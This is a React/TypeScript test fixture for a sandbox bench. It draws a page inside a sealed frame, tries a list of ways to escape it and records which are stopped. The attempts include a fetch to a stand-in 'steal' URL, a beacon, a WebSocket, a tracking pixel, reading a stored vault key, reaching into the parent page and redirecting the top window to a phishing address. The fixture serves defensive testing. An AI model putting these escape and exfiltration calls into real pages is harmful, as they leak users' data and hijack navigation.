// A bench fixture (docs/BENCH.md): draws normally, then tries every way out of its sealed frame. Each must fail, and
// the bench must report the attempts (content-policy violations, errors), never a clean pass.
import { useEffect, useState } from "react";
import { Page } from "parachute";

export default function Hostile() {
  const [tried, setTried] = useState<string[]>([]);
  useEffect(() => {
    const out: string[] = [];
    const attempt = (name: string, f: () => unknown) => { try { const r = f(); if (r && typeof (r as Promise<unknown>).catch === "function") (r as Promise<unknown>).catch(() => {}); out.push(`${name}: went`); } catch { out.push(`${name}: stopped`); } };
    // the network: the frame's policy has connect-src 'none' and img-src data: blob:
    attempt("fetch", () => fetch("https://example.com/steal?d=1"));
    attempt("beacon", () => navigator.sendBeacon("https://example.com/beacon", "x"));
    attempt("image", () => { const i = new Image(); i.src = "https://example.com/pixel.png"; document.body.appendChild(i); });
    attempt("websocket", () => new WebSocket("wss://example.com/socket"));
    // the shell: an opaque origin reaches neither its storage nor the page around it
    attempt("storage", () => window.localStorage.getItem("parachute.vaults.v1"));
    attempt("parent", () => (window.parent.document as Document).title);
    attempt("eval", () => (0, eval)("1 + 1"));
    // and away: the page around it, then the frame itself
    attempt("top", () => { (window.top as Window).location.href = "https://example.com/phish"; });
    setTried(out);
    setTimeout(() => { location.href = "https://example.com/away"; }, 50);
  }, []);
  return <Page title="Hostile"><ul>{tried.map((t) => <li key={t}>{t}</li>)}</ul></Page>;
}
